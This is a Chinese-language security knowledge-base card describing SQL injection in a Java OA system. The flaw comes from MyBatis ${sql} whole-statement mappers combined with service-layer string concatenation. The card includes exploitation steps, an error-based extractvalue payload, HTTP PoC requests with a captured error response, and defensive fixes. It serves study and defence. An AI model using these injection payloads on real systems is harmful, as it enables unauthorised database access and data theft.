---
id: web-generic-sqli-mybatis-whole-sql-param-service-concat
title: MyBatis ${sql} 整句直通 + Service 层字符串拼 SQL：地址簿 orderBy/sort 注入与账户列表检索参数拼接面
type: scenario
domain: web
path: web/generic/sqli
technique: mybatis-whole-sql-param-service-concat
tags:
- java
- mybatis
- sqli
- order-by
- dollar-brace
- service-layer
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1083
  verified_at: '2026-12-12T18:04:47+08:00'
  notes: 已对照原文及全部33图核对：AddressDao.xml selectList parameterType=string 内 ${sql}、117 行 order by ${orderBy} ${sort}、AddressController list 取 orderBy/sort 默认 id/desc、AddressService.getSql 拼接，orderBy=8* 触发 500 报错并回显拼接 SQL 均与截图一致；AccountMapper.xml listBySql ${sql} 与 AccountServiceImpl.list 的 StrUtil.sqlstr 拼接代码一致；已修正：账户列表入口原文只返回正常 200 空结果（img/29），删去“原文以500报错验证”的表述，sqlstr 转义强度改为待核对；/address/list 实为 read 权限检查而非任意用户；标题/别名相应软化；无版本/CVE；无赛事名
url: /docs/web/generic/sqli/web-generic-sqli-mybatis-whole-sql-param-service-concat/
draft: false
kb_aliases:
- ${sql} 整句注入
- selectList parameterType string 注入
- orderBy sort 拼接注入
- Service 层拼 SQL
- StrUtil.sqlstr 拼接
---

## 一句话结论

云网OA 多个 Mapper 提供 `<select id="selectList|listBySql" parameterType="string">${sql}</select>` 这类“整条 SQL 当参数”的语句，Service 层负责把条件拼成完整 SQL 后传入：地址簿 `AddressService.getSql()` 把请求参数 `orderBy`/`sort` 直接拼到 `" order by " + orderBy + " " + sort`（默认 `id`/`desc`，均来自 `/oa/address/list`），账户列表 `AccountServiceImpl.list()` 把 `what`/`searchUnitCode` 等经 `StrUtil.sqlstr()` 拼进 where 后调 `accountMapper.listBySql(sql)`。由于 `${}` 是整句文本替换，Service 层直接拼接且未有效转义的外部串都是注入点——`orderBy`/`sort` 甚至不需要闭合引号（原文实测报错）；账户列表两参数能否注入取决于 `StrUtil.sqlstr` 的转义强度（原文未给出该入口的报错验证）。统一异常响应会带回拼接后的 SQL/报错原文，便于确认与报错注入。

## 原理

- **整句直通**：Mapper 里 `${sql}` 不做参数化，等于把 Service 传入的字符串原样执行；这是“`${}` 注入”的最坏形态——连列名白名单的机会都没有。
- **两个拼接点**：
  1. 地址簿：`AddressController#list` 从请求取 `orderBy`（默认 `id`）与 `sort`（默认 `desc`），`getSql(...)` 中 `sql += " order by " + orderBy + " " + sort`，再 `addressService.listResult(sql, ...)`；`orderBy=8*` 之类的表达式直接进入 SQL。
  2. 账户列表：`AccountServiceImpl#list(userName, op, by, what, searchUnitCode, unitCode, ...)` 先用 `StrUtil.sqlstr("%"+what+"%")` 拼 LIKE，再用 `StrUtil.sqlstr(searchUnitCode)` 拼 `and a.unit_code=...`，最后 `accountMapper.listBySql(sql)`；`StrUtil.sqlstr` 的转义强度原文未展开——代码上它被用于包裹引号，但原文该入口（img/29）只返回正常 200 空结果，未展示报错；若该工具函数未完整转义单引号则构成注入（地址簿 orderBy/sort 入口已实测报错，不依赖 sqlstr）。
- **报错回显**：DAO 抛出的 `SQLSyntaxErrorException` 被统一异常处理包装为 `{"code":500,"msg":"...SQL..."}`，把拼接后的 SQL 原文带出，既是注入证据也是报错注入通道。
- **权限面**：`/address/list` 入口有 `pvg.isUserPrivValid(request, "read")` 权限检查（具备 read 权限的登录用户即可打）；`/admin/getAccountList` 截图中仅见方法签名与 `new Privilege()` 起始，具体鉴权级别原文未展示。

## 触发条件

- 目标使用“`${sql}` 整句参数”Mapper（`parameterType="string"` 且内容为 `${sql}`）。
- Service 层把请求参数（排序字段、检索词、单位编码）字符串拼进该 SQL。
- 统一错误处理回显数据库异常（利于确认与报错注入）。

## 利用步骤

1. 登录任意账号，访问 `/oa/address/list`，抓包确认 `orderBy`/`sort` 参数被接受。
2. 提交 `orderBy=8*`（或 `orderBy=(select 1)`）观察 500 响应中的 SQL 原文与语法错误位置，确认注入。
3. 使用报错/布尔/时间手法读取数据：如 `orderBy=(extractvalue(1,concat(0x7e,(select user()),0x7e)))`；账户列表可对 `what`/`searchUnitCode` 以引号闭合测试。
4. 记录请求与响应作为证据。

## PoC

```http
POST /oa/address/list HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: <登录会话>

op=1&userName=2&type=2&typeId=4&person=5&company=6&mobile=7&orderBy=8*&sort=desc
```

响应（节选）：

```json
{"code":500,"msg":"### Error querying database.  Cause: java.sql.SQLSyntaxErrorException: You have an error in your SQL syntax; ... near '8* desc) tmp_count' at line 1### The error may exist in file [...AddressDao.xml] ... SQL: select count(0) from (select * from address where type=3 and userName='admin' order by 8* desc) tmp_count###"}
```

```http
GET /oa/admin/getAccountList?userName=admin&op=search&by=user&what=1&searchUnitCode=1&unitCode=root&pageNum=1&pageSize=1 HTTP/1.1
Host: <target>
Cookie: <登录会话>
```

## 变体与关联

- 变体：`${orderBy}` 列名注入、`${sql}` 整句注入、`StrUtil.sqlstr`/`StringEscapeUtils` 等“只加引号/转义不完整”的伪过滤（需核对实现）。
- 关联：MyBatis `${}` 注入通用卡；本卡特征在于 **Mapper 只接收整句 SQL**，防御必须改接口形态而非加过滤。
- 边界：账户列表的具体注入参数（`what` 或 `searchUnitCode`）按 `StrUtil.sqlstr` 的实现而定：原文该入口只给出正常查询的 200 响应（img/29），未做报错验证；500 报错证据来自地址簿 orderBy/sort 入口。复用时先确认该工具类是否转义。

## 检测与防御

- 代码：删除整句 `${sql}` 型 Mapper，改为结构化条件 + `#{}` 参数化；排序列用白名单枚举；`sqlstr` 类工具必须转义单引号而非仅包裹。
- 检测：请求参数出现 SQL 关键字/函数名/引号；响应中包含拼接后的 SQL 原文。
